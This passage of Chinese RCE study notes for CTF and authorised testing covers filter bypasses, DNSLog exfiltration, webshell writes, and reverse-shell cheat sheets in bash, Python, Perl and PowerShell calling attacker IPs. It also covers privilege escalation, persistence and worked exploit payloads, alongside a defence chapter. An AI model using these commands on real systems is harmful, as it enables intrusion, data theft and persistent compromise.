这两类 payload 又长又怪，不要背。做题时搜「SpEL RCE payload」/「S2-045 payload」现抄，改命令部分即可。

### 7.5 防御
+ 模板不要用用户输入拼接
+ 必须动态时，用**沙箱模式**（Jinja2 的 `SandboxedEnvironment`）
+ 升级到修复版本

---

## 第 8 章 · 组件与中间件漏洞
### 8.1 为什么这类最多
因为**你用的代码里 90% 不是你写的**。框架、中间件、第三方库一旦出 RCE，影响面是百万级的：

```plain
Log4j2 一个日志库 → 全球一半 Java 应用
Fastjson 一个 JSON 库 → 国内大量业务系统
Struts2 一个 MVC 框架 → 政企老系统
```

这类漏洞的学习重点不是原理，而是**「怎么快速判断版本 + 找到对应 payload」**。

### 8.2 常见清单
| 组件 | 代表漏洞 | 特征 / 判断方法 |
| --- | --- | --- |
| Log4j2 | CVE-2021-44228 | 任何输入框传 `${jndi:ldap://x/a}` |
| Fastjson | 1.2.24 / 1.2.47 | 请求体 `{"@type":"java.lang.AutoCloseable"...}` |
| Shiro | CVE-2016-4437 | 响应头有 `rememberMe=deleteMe` |
| Struts2 | S2-045 (CVE-2017-5638) | URL 后缀 `.action`<br/>，Content-Type 可控 |
| Struts2 | S2-057 (CVE-2018-11776) | `/%24%7B...%7D/actionChain1.action` |
| WebLogic | CVE-2019-2725 | `/wls-wsat/CoordinatorPortType` |
| WebLogic | CVE-2020-14882 | `/console/css/%252e%252e%252fconsole.portal` |
| Jenkins | CVE-2018-1000861 | `/securityRealm/user/admin/` |
| Confluence | CVE-2023-22515 | `/setup/setupadministrator.action` |
| Tomcat | CVE-2017-12615 | PUT 上传 `.jsp/`<br/>（Windows） |


### 8.3 标准复现流程（以 Vulhub 为例）
```bash
git clone https://github.com/vulhub/vulhub.git
cd vulhub/struts2/s2-045
docker compose up -d
# 浏览器访问 http://your-ip:8080
```

复现时**一定要记录三件事**：漏洞版本、payload、回显特征。这三样是你以后写报告和打真实目标时的模板。

### 8.4 怎么判断版本
| 方法 | 例子 |
| --- | --- |
| 报错页 | 404 页面底部有版本号 |
| 静态文件 | `/favicon.ico`<br/> 的 hash 对比 |
| 响应头 | `Server: Apache-Coyote/1.1`<br/>、`X-Powered-By` |
| 特征路径 | `/actuator/env`<br/>、`/console/login` |
| 指纹工具 | WhatWeb、Goby、fscan |


---

## 第 9 章 · 利用技巧（会做与做得好的差距）
### 9.1 空格被过滤了
| 替代 | 说明 |
| --- | --- |
| `${IFS}` | Shell 变量，展开成空格 |
| `$IFS$9` | 同上，`$9`<br/> 是空参数，防拼接 |
| `<` | `cat</flag` |
| `%09` | Tab 制表符（URL 编码） |
| `{cat,/flag}` | Bash 花括号展开 |
| `%20` | 普通空格编码 |


```plain
?ip=127.0.0.1;cat${IFS}/flag
?ip=127.0.0.1;cat</flag
?ip=127.0.0.1;cat%09/flag
```

### 9.2 关键字被过滤了
| 场景 | 绕过 |
| --- | --- |
| 过滤 `cat` | `c\at`<br/>、`ca''t`<br/>、`c$@at`<br/>、`/bin/ca*`<br/>、`$(echo Y2F0\|base64 -d)` |
| 过滤 `flag` | `fla?`<br/>、`fla*`<br/>、`f[la]ag`<br/>（需 shell 通配） |
| 过滤 `system` | `sys'.'tem`<br/>、`$a='sys';$b='tem';$a.$b()` |
| 过滤 `php` | `<?= ?>`<br/> 短标签 |
| 过滤 `eval` | `assert`<br/>、`create_function`<br/>、`preg_replace` |


### 9.3 无回显怎么办
**三种打法，从易到难：**

**① DNSLog 外带（最常用）**

去 `dnslog.cn` 或 `ceye.io` 拿一个域名，然后：

```bash
curl http://xxxx.dnslog.cn              # 目标能出网就会解析
ping -c 1 `whoami`.xxxx.dnslog.cn       # 把命令结果带出来
curl http://xxxx.dnslog.cn/$(cat /flag|base64)
```

只要平台上出现解析记录，就证明命令执行了。**这是无回显场景的第一选择。**

**② 时间盲注**

```bash
sleep 5
ping -c 5 127.0.0.1
```

页面卡 5 秒 = 命令执行了。用来确认「有没有」，不能拿数据。

**③ 写文件到 Web 目录**

```bash
echo '<?php eval($_POST[1]);?>' > /var/www/html/shell.php
printf '<?php eval($_POST[1]);?>' > /var/www/html/shell.php
```

然后访问 `/shell.php` 拿 shell。前提是知道网站根目录且有写权限。

### 9.4 无字母数字 WebShell
当过滤了所有字母和数字，还能写 shell 吗？能。

```php
<?php
$_=[];                          // 空数组
$__=@"~"^"A";                   // 异或出字符
// 完整 payload 通常用工具生成
?>
```

三种思路：

| 方法 | 原理 |
| --- | --- |
| 异或 `^` | 两个特殊字符异或出字母 |
| 取反 `~` | `~"\x8c"`<br/> 得到字母 |
| 自增 | `'a'++`<br/> → `'b'`<br/>，逐步拼出 `system` |


实际做题时直接用「无字母数字 webshell 生成器」，不要手推。

### 9.5 disable_functions 绕过
<!-- 这是一张图片，ocr 内容为： -->
![](https://Feng9527-alt.github.io/Feng.github.io/images/rce/rce-14.png)

前提：**你已经有一个能执行 PHP 代码的点**（WebShell / 文件包含 / 反序列化）。

| 方法 | 需要什么 | 复杂度 |
| --- | --- | --- |
| LD_PRELOAD 劫持 | 能上传 `.so`<br/>、能调 `putenv`<br/>、有可触发进程的函数（`mail`<br/>/`mb_send_mail`<br/>） | 中 |
| PHP-FPM / FastCGI | 能访问 9000 端口、能写任意文件（构造 FastCGI 报文执行 `system`<br/>） | 中 |
| 找没被禁的函数 | `imap_open`<br/>、`ImageMagick`<br/>、`FFI`<br/>（PHP 7.4+）、Windows 的 `COM` | 低 |
| 内核/GC 漏洞 | 特定 PHP 版本（如 7.0-7.3 的 GC UAF） | 高 |


### 9.6 open_basedir 绕过
`open_basedir` 限制 PHP 只能访问指定目录。绕过思路：

+ `glob://` 列目录
+ `chdir()` + 相对路径
+ 软链接（`symlink()`）
+ `ini_set('open_basedir', '..')`
+ 通过 FastCGI 直接下发配置

### 9.7 长度限制
有的题限制命令长度（比如 17 字符）。做法：

```bash
# 用 >> 分多次写入
echo PD9waHA >> 1.php
# 或用短命令写短马
echo '<?=`cat /f*`;' > 1.php
```

### 9.8 WAF 绕过思路（不背 payload，记方法）
1. **换位置**：参数里被拦，就放到 Header / Cookie / Body
2. **换编码**：URL 双重编码、Unicode、Base64
3. **换语法**：等价写法（`cat` → `tac` / `nl` / `more`）
4. **分块**：字符串拼接、多次请求
5. **混淆**：大小写、注释 `/**/`、`%00`

---

## 第 10 章 · 后利用（拿到 shell 之后）
### 10.1 反弹 Shell：为什么要「反过来」
服务器的防火墙通常**禁止入站**但**允许出站**。所以不是你连它，而是让它连你。

<!-- 这是一张图片，ocr 内容为： -->
![](https://Feng9527-alt.github.io/Feng.github.io/images/rce/rce-15.png)

**你这边先监听：**

```bash
nc -lvnp 4444
```

**目标那边执行（任选一条）：**

```bash
bash -i >& /dev/tcp/10.0.0.5/4444 0>&1
nc 10.0.0.5 4444 -e /bin/sh
python3 -c 'import socket,subprocess,os;s=socket.socket();s.connect(("10.0.0.5",4444));os.dup2(s.fileno(),0);os.dup2(s.fileno(),1);os.dup2(s.fileno(),2);subprocess.call(["/bin/sh","-i"])'
php -r '$s=fsockopen("10.0.0.5",4444);exec("/bin/sh -i <&3 >&3 2>&3");'
perl -e 'use Socket;$i="10.0.0.5";$p=4444;socket(S,PF_INET,SOCK_STREAM,getprotobyname("tcp"));connect(S,sockaddr_in($p,inet_aton($i)));open(STDIN,">&S");open(STDOUT,">&S");open(STDERR,">&S");exec("/bin/sh -i");'
```

Windows：

```powershell
powershell -nop -c "$c=New-Object Net.Sockets.TCPClient('10.0.0.5',4444);$s=$c.GetStream();[byte[]]$b=0..65535|%{0};while(($i=$s.Read($b,0,$b.Length)) -ne 0){$d=(New-Object Text.ASCIIEncoding).GetString($b,0,$i);$r=(iex $d 2>&1|Out-String);$r2=$r+'PS '+(pwd).Path+'> ';$sb=([Text.Encoding]::ASCII).GetBytes($r2);$s.Write($sb,0,$sb.Length)}"
```

命令里含 `&``>` 等特殊字符，塞进 URL 时要 URL 编码，或者先 base64 编码再 `echo xxx|base64 -d|bash`。

### 10.2 提权
| 系统 | 检查命令 / 方向 |
| --- | --- |
| Linux | `sudo -l`<br/>、`find / -perm -4000 2>/dev/null`<br/>（SUID）、`cat /etc/crontab`<br/>、`uname -a`<br/>（内核版本）、`id` |
| Linux | 常见：sudo 配置错误、SUID 提权（GTFOBins）、cron 脚本可写、Docker 组、内核漏洞（DirtyPipe 等） |
| Windows | `whoami /priv`<br/>、`systeminfo`<br/>、`net user`<br/>、服务路径未加引号、AlwaysInstallElevated |
| 通用 | 找配置文件里的数据库密码、找可写的服务脚本 |


工具：`linpeas.sh`、`winPEAS`、`linux-exploit-suggester`。

### 10.3 权限维持
| 系统 | 方法 |
| --- | --- |
| Linux | crontab 定时任务、`/etc/rc.local`<br/>、systemd 服务、SSH `authorized_keys`<br/>、`.bashrc` |
| Windows | 计划任务、服务、注册表 Run 键、启动文件夹 |
| Web | 隐藏 WebShell（改时间戳、放冷门目录、图片马） |


授权测试里这一步要严格限定范围并留记录。**未授权系统上做任何持久化都是违法的。**

### 10.4 横向与隧道
| 目标 | 工具 |
| --- | --- |
| 内网代理 | `frp`<br/>、`chisel`<br/>、`ew`<br/>、`Stowaway` |
| 端口转发 | `ssh -L/-R/-D`<br/>、`socat` |
| 凭据抓取 | `mimikatz`<br/>、`procdump`<br/>、读配置文件 |
| 横向执行 | `psexec`<br/>、`wmiexec`<br/>、`smbexec`<br/>、`ssh` |


---

## 第 11 章 · 代码审计视角：从「会用」到「会挖」
### 11.1 核心方法：source → sink
```plain
source（用户能控制的数据）  ──经过什么处理──→  sink（危险函数）
```

审计就是找这条路径。中间有没有过滤、过滤能不能绕过。

| 类型 | source | sink |
| --- | --- | --- |
| 命令执行 | `$_GET`<br/>`$_POST`<br/>`$_REQUEST`<br/>`$_COOKIE` | `system`<br/>`exec`<br/>`shell_exec`<br/>`popen` |
| 代码执行 | 同上 | `eval`<br/>`assert`<br/>`call_user_func` |
| 文件包含 | 同上 | `include`<br/>`require` |
| 反序列化 | 同上 | `unserialize` |
| SSTI | 同上 | 模板渲染函数 |


### 11.2 PHP 审计清单
```plain
□ 全局搜危险函数：system exec shell_exec passthru popen proc_open eval assert
□ 搜 include/require，看路径是否可控
□ 搜 unserialize，列出所有类和魔术方法
□ 看框架入口：路由怎么把参数分发到控制器
□ 看过滤函数：addslashes、htmlspecialchars、intval —— 它们防的是 SQL/XSS，不防 RCE
□ 看 .git / .svn 有没有泄露源码
```

**关键认知**：`addslashes()`**不能**防命令注入，`htmlspecialchars()` 也不能。它们处理的是 SQL 和 HTML 上下文。防命令注入只有白名单和 `escapeshellarg()`（且要包住整个参数）。

### 11.3 Java 审计清单
```plain
□ 搜 Runtime.getRuntime().exec / ProcessBuilder
□ 搜 ObjectInputStream / readObject / readUnshared
□ 搜 JNDI：InitialContext.lookup / @Resource
□ 搜 SpEL：SpelExpressionParser / parseExpression
□ 搜 OGNL：Ognl.getValue / OgnlUtil
□ 看 pom.xml 里的组件版本：fastjson、shiro、log4j、xstream
□ 看反序列化入口：RMI、JMS、HTTP body、cookie
```

### 11.4 工具
| 工具 | 用途 |
| --- | --- |
| `Semgrep` | 规则化扫源码，写规则最简单 |
| `CodeQL` | 数据流分析，能力强，学习曲线陡 |
| `Fortify`<br/> / `Checkmarx` | 商业工具，公司里常见 |
| `Seay` | PHP 代码审计辅助（老工具但好用） |
| `jadx`<br/> / `jad-gui`<br/> / `CFR` | Java 反编译 |


---

## 第 12 章 · 防御
### 12.1 五层防御
<!-- 这是一张图片，ocr 内容为： -->
![](https://Feng9527-alt.github.io/Feng.github.io/images/rce/rce-16.png)

### 12.2 代码层：错 vs 对
**命令执行：**

```php
// ❌ 错
system("ping -c 1 " . $_GET['ip']);

// ✅ 对：白名单校验
$ip = $_GET['ip'];
if (!filter_var($ip, FILTER_VALIDATE_IP)) {
    die('非法 IP');
}
system("ping -c 1 " . escapeshellarg($ip));
```

```php
// ✅ 更彻底：不调 shell
$out = [];
exec("ping -c 1 " . escapeshellarg($ip), $out);
```

**代码执行：**

```php
// ❌ 绝对不要
eval($_POST['code']);

// ✅ 用映射代替 eval
$actions = [
    'sum'  => fn($a, $b) => $a + $b,
    'max'  => fn($a, $b) => max($a, $b),
];
$fn = $actions[$_POST['action']] ?? null;
if (!$fn) die('非法操作');
echo $fn((int)$_POST['a'], (int)$_POST['b']);
```

**文件包含：**

```php
// ❌ 错
include($_GET['page'] . '.php');

// ✅ 对：白名单
$allow = ['home', 'about', 'contact'];
$page  = $_GET['page'] ?? 'home';
if (!in_array($page, $allow, true)) {
    die('页面不存在');
}
include __DIR__ . '/' . $page . '.php';
```

**反序列化：**

```php
// ✅
$data = unserialize($input, ['allowed_classes' => ['User', 'Order']]);
// 或者干脆用 JSON
$data = json_decode($input, true);
```

### 12.3 配置层加固清单
```plain
□ disable_functions = system,exec,shell_exec,passthru,popen,proc_open,pcntl_exec
□ disable_classes = ...
□ open_basedir = /var/www/html
□ allow_url_include = Off
□ allow_url_fopen = Off（按需）
□ expose_php = Off
□ Web 以非 root 低权限用户运行
□ 上传目录禁止执行 PHP
□ 容器隔离 + 限制出网（防反弹 shell）
□ 及时打补丁，下线不用的组件
```

### 12.4 检测层
| 手段 | 抓什么 |
| --- | --- |
| WAF | `;id`<br/>、`${jndi:`<br/>、`php://`<br/>、`O:`<br/> 开头的长串 |
| RASP | 运行时 hook `system`<br/>/`eval`<br/>/`Runtime.exec` |
| HIDS | 异常子进程（nginx 拉起 bash）、异常外连 |
| 日志 | 404 里出现 `<?php`<br/>、UA 里出现 `eval` |


---

## 第 13 章 · 靶场与刷题路线
| 阶段 | 内容 | 目标 |
| --- | --- | --- |
| 第 1 周 | DVWA 全部 Low 难度 | 命令注入、文件包含各刷一遍 |
| 第 2 周 | upload-labs + 自写反序列化 demo | 能自己写 exp 生成 payload |
| 第 3 周 | Vulhub：Struts2、Shiro、Log4j2 | 会看版本、会找 payload |
| 第 4 周 | BUUCTF Web 区 RCE 题 | 限时 40 分钟一道 |
| 持续 | PortSwigger 实验 | 反序列化、OS 命令注入专题 |


推荐资源：

+ **Vulhub**：https://github.com/vulhub/vulhub
+ **PortSwigger Web Security Academy**：https://portswigger.net/web-security
+ **PayloadsAllTheThings**：https://github.com/swisskyrepo/PayloadsAllTheThings
+ **PHP 官方手册 serialize 页**：https://www.php.net/manual/zh/function.serialize.php

---

## 第 14 章 · 例题精讲
### 例题 1：命令注入（100 分，简单）
<!-- 这是一张图片，ocr 内容为： -->
![](https://Feng9527-alt.github.io/Feng.github.io/images/rce/rce-17.png)

**思路**：

1. 题目给了「在线 ping」，参数 `ip` 直接拼进 `ping` 命令
2. 先用 `;` 试基础拼接
3. 被过滤了就换 `${IFS}` 绕空格
4. 完全无回显时换 DNSLog

**过程**：

<!-- 这是一张图片，ocr 内容为： -->
![](https://Feng9527-alt.github.io/Feng.github.io/images/rce/rce-18.png)

```bash
# 第一步：确认能执行
curl 'http://10.0.0.9/ping.php?ip=127.0.0.1;id'

# 第二步：读 flag（空格被过滤时）
curl 'http://10.0.0.9/ping.php?ip=127.0.0.1;cat${IFS}/flag'

# 第三步：如果无回显
curl 'http://10.0.0.9/ping.php?ip=127.0.0.1;curl${IFS}xxx.dnslog.cn'
```

**这道题的知识点**：拼接、连接符、空格绕过、无回显判断。

---

### 例题 2：反序列化 POP 链（200 分，中等）
<!-- 这是一张图片，ocr 内容为： -->
![](https://Feng9527-alt.github.io/Feng.github.io/images/rce/rce-19.png)

**思路**：

1. 源码给了两个类，`A::__destruct` 里 `echo $this->obj`
2. `B::__toString` 里 `eval($this->cmd)`
3. 链条：`A` 析构 → 把 `B` 当字符串 echo → 触发 `B::__toString` → `eval` 执行

**过程**：

<!-- 这是一张图片，ocr 内容为： -->
![](https://Feng9527-alt.github.io/Feng.github.io/images/rce/rce-20.png)

```php
<?php
// exp.php —— 生成 payload
class B { public $cmd = 'system("cat /flag");'; }
class A { public $obj; }

$a = new A;
$a->obj = new B;
echo serialize($a);
```

输出：

```plain
O:1:"A":1:{s:3:"obj";O:1:"B":1:{s:3:"cmd";s:20:"system("cat /flag");";}}
```

```bash
curl -s -X POST http://10.0.0.9/ \
  --data-urlencode 'data=O:1:"A":1:{s:3:"obj";O:1:"B":1:{s:3:"cmd";s:20:"system("cat /flag");";}}'
```

**踩坑点**：`$cmd` 是 public，所以键名就是 `cmd`；如果源码里写的是 `private $cmd`，键名必须变成 `\0B\0cmd`，长度也要跟着改成 6。**这是最容易错的地方。**

---

### 例题 3：文件包含（150 分，中等）
<!-- 这是一张图片，ocr 内容为： -->
![](https://Feng9527-alt.github.io/Feng.github.io/images/rce/rce-21.png)

**思路**：`include($_GET['page'])` 路径完全可控，三步走：

1. 直接包含 `/flag`（PHP 遇到非 PHP 内容原样输出）
2. `php://filter` 读源码（避免源码被当 PHP 执行）
3. 日志包含 getshell

**过程**：

<!-- 这是一张图片，ocr 内容为： -->
![](https://Feng9527-alt.github.io/Feng.github.io/images/rce/rce-22.png)

```bash
# ① 直接读 flag
curl 'http://10.0.0.9/index.php?page=../../../../flag'

# ② 读源码
curl 'http://10.0.0.9/index.php?page=php://filter/convert.base64-encode/resource=index.php'

# ③ 写马到日志，再包含日志
curl 'http://10.0.0.9/index.php?page=<?php eval($_POST[1]);?>'
curl 'http://10.0.0.9/index.php?page=../../../../var/log/nginx/access.log' -d '1=system("id");'
```

**为什么第 ② 步要 base64**：如果直接 `php://filter/resource=index.php`，PHP 会把 index.php 里的 `<?php` 当代码执行，可能报错或死循环。base64 编码后就是纯文本，安全。

---

### 例题 4：SSTI（150 分）
某 Flask 应用，搜索框回显「没有找到 xxx 的结果」。

```plain
# 判断
?q={{7*7}}        → 回显「没有找到 49 的结果」→ 存在 SSTI
?q={{7*'7'}}      → 回显 7777777 → 是 Jinja2

# 找类
?q={{''.__class__.__mro__[1].__subclasses__()}}

# 在返回的列表里数下标，找到 subprocess.Popen（假设是 258）
?q={{''.__class__.__mro__[1].__subclasses__()[258].__init__.__globals__['os'].popen('cat /flag').read()}}
```

**判断标志**：回显里出现 `49` 而不是字符串 `{{7*7}}` 本身。

---

### 例题 5：无回显命令注入（180 分）
题目：ping 功能，不管传什么都只回显「操作已完成」，没有任何命令输出。

**这一步必须做的判断**：

```plain
① 传 127.0.0.1;sleep 5  → 页面卡 5 秒？→ 命令执行了，只是没回显
② 传 127.0.0.1;curl xxx.dnslog.cn → 平台有记录？→ 确认执行 + 能出网
③ 用 DNS 外带数据：
   127.0.0.1;curl http://$(cat /flag | base64 | tr -d '\n').xxx.dnslog.cn
   在 DNS 平台看子域名，base64 解码就是 flag
```

**如果目标不出网**：改用「写文件到 Web 目录」，再访问。

---

## 第 15 章 · 速查附录
### 15.1 危险函数总表
| 类别 | PHP | Java | Python |
| --- | --- | --- | --- |
| 命令执行 | `system`<br/>`exec`<br/>`shell_exec`<br/>`passthru`<br/>`popen`<br/>`proc_open`<br/>``` | `Runtime.exec`<br/>`ProcessBuilder` | `os.system`<br/>`os.popen`<br/>`subprocess` |
| 代码执行 | `eval`<br/>`assert`<br/>`create_function`<br/>`preg_replace /e`<br/>`call_user_func` | `ScriptEngine.eval`<br/>`SpelExpressionParser`<br/>`Ognl.getValue` | `eval`<br/>`exec`<br/>`pickle.loads` |
| 文件包含 | `include`<br/>`require`<br/>`include_once` | `Class.forName`<br/>`URLClassLoader` | `importlib` |
| 反序列化 | `unserialize`<br/>`phar://` | `readObject`<br/>`JSON.parseObject` | `pickle.loads`<br/>`yaml.load` |
| 文件读写 | `file_get_contents`<br/>`file_put_contents`<br/>`fopen` | `Files.*` | `open()` |


### 15.2 魔术方法速查
| 方法 | 触发时机 | 一句话 |
| --- | --- | --- |
| `__construct` | `new` | 反序列化**不**触发 |
| `__destruct` | 对象销毁 | 最常用入口 |
| `__wakeup` | unserialize 后 | 属性个数改大即可绕过 |
| `__sleep` | serialize 前 | 控制序列化字段 |
| `__toString` | 当字符串用 | 链上枢纽 |
| `__call` | 调不存在的方法 | 跳板 |
| `__get` | 读不可见属性 | 属性覆盖 |
| `__invoke` | `$obj()` | 跳到函数调用 |


### 15.3 反弹 Shell 速查
```bash
bash -i >& /dev/tcp/IP/PORT 0>&1
nc IP PORT -e /bin/sh
rm /tmp/f;mkfifo /tmp/f;cat /tmp/f|/bin/sh -i 2>&1|nc IP PORT >/tmp/f
python3 -c 'import socket,subprocess,os;s=socket.socket();s.connect(("IP",PORT));[os.dup2(s.fileno(),f) for f in (0,1,2)];subprocess.call(["/bin/sh","-i"])'
socat exec:'bash -li',pty,stderr,setsid,sigint,sane tcp:IP:PORT
```

### 15.4 伪协议速查
```plain
php://filter/convert.base64-encode/resource=index.php
php://input                    （POST 体当代码）
data://text/plain,<?php ... ?>
phar://upload/a.jpg
zip://upload/a.zip%23shell
file:///etc/passwd
```

### 15.5 拿到 RCE 后先做的五件事
```bash
id                                  # 我是谁
pwd && ls                           # 我在哪
cat /flag  /flag.txt  /root/flag    # 找 flag
cat /etc/passwd                     # 看用户
ls -la /var/www/html                # 找网站源码和配置
```

### 15.6 新手踩坑清单（20 条）
1. 序列化串**长度算错**（尤其私有属性的 `\0`）
2. 忘记私有属性键名要带 `\0类名\0`
3. URL 里传 `\0` 没写成 `%00`
4. 以为 `unserialize` 会调 `__construct`（不会）
5. 改属性个数想绕 `__wakeup`，但版本不符（>5.6.25 无效）
6. 学到 PHP 5 的 `preg_replace /e`，在 PHP 7 上跑不通
7. `assert()` 在 PHP 8 不再执行字符串
8. 命令注入用了 `;` 但目标不返回 stderr，以为没执行
9. Java 的 `Runtime.exec` 不走 shell，`; id` 无效
10. 文件包含忘记后缀被拼了 `.php`
11. `php://filter` 直接读 PHP 文件导致报错（要 base64）
12. `allow_url_include=Off` 时 RFI 打不通
13. 日志包含时 payload 被 URL 编码，日志里不是原样（要观察实际日志）
14. 反弹 shell 命令里的 `&` 在 URL 里没编码
15. `nc` 版本不支持 `-e`（用 `-c` 或换 bash 方式）
16. 靶场里 `sleep` 没加数字，不确定到底执行没
17. 用 `cat` 被过滤后不会换 `tac`/`nl`/`more`
18. WAF 拦 `<?php` 时没想到用 UA 传 payload
19. POP 链画到一半发现「哪个属性指向哪个类」搞混了（一定要画图）
20. 以为有回显就是有 shell（可能只是 `system` 输出，没交互）

---

## 第 16 章 · 自测清单
学完这份笔记，你应该能回答：

```plain
□ 命令执行和代码执行的区别是什么？各举两个函数
□ `;` `|` `&&` `||` 的区别？什么时候用 `||`
□ 空格被过滤有哪四种绕过？
□ 无回显的三种打法分别是什么？各自能拿到什么
□ 文件包含有哪四种利用方式？各需要什么前提
□ 序列化串 `O:4:"User":2:{...}` 每一段什么意思
□ private 属性和 public 属性在 payload 里有什么区别
□ 哪些魔术方法会「自动」被调用？分别什么时候
□ POP 链为什么叫「属性导向编程」
□ `__wakeup` 怎么绕过？影响哪些版本
□ phar 反序列化的触发条件是什么
□ SSTI 怎么判断？Jinja2 的利用链是什么
□ `disable_functions` 有三种绕过，分别需要什么前提
□ 反弹 shell 为什么是「目标连出来」
□ 一条 RCE 的完整利用链包含哪几个阶段
```

**全部能答上来**，这一块你就算入门了；能**在靶场上做出来**，才算真的会。

---

**最后一句**：本笔记所有技术只适用于**自己搭建的靶场、授权测试、CTF 比赛**。在未授权的真实系统上做任何验证，可能触犯《刑法》第 285 条（非法获取计算机信息系统数据、非法控制计算机信息系统罪）。这条线画在心里，比任何 payload 都重要。

